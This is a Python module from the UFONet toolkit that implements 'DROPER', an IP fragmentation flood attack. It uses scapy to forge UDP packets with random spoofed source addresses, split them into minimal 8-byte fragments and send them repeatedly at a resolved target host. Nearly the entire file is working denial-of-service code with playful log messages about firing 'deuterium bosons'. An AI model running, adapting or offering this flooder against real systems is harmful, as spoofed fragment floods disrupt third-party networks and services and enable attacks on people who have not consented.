#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

# UFONet IP FRAGMENTATION flooder (DROPER)
def randIP():
    ip = ".".join(map(str, (random.randint(0,255)for _ in range(4))))
    return ip

def randInt():
    x = random.randint(1,65535) # TCP ports
    return x

def droperize(ip, sport, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        for x in range (0,int(rounds)):
            n=n+1
            s_zombie_port = randInt() 
            IP_p = IP()
            IP_p.src = randIP()
            try:
                IP_p.dst = ip
            except Exception:
                print("[Error] [AI] [DROPER] Imposible to resolve IP from 'target' -> [Aborting!]\n")
                break
            TCP_l = TCP()
            TCP_l.sport = s_zombie_port
            TCP_l.dport = sport
            try:
                payload="A"*254+"B"*2 # 256b = 32frags @ 8B
                packet=IP(src=IP_p.src,dst=IP_p.dst,id=12345)/UDP(sport=TCP_l.sport,dport=TCP_l.dport)/payload
                frags=fragment(packet,fragsize=8) # fragment size (min allowed by IP spec)
                for f in frags:
                    send(f, verbose=0)
                print("[Info] [AI] [DROPER] Firing 'deuterium bosons' ["+str(n)+"] -> [DROPING!]")
                cfg.pace(default=1.0)
            except Exception:
                print("[Error] [AI] [DROPER] Failed to engage with 'deuterium bosons' ["+str(n)+"]")
    except Exception:
        print("[Error] [AI] [DROPER] Failing to engage... -> Is still target online? -> [Checking!]")

class DROPER(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] 'IP FRAGMENTATION' (DROPER) is ready to fire: [" , rounds, "deuterium bosons ]")
        target, sport = target_host_port(target)
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [DROPER] " + str(_gate))
            return
        droperize(ip, sport, rounds, cfg) # attack with DROPER using threading
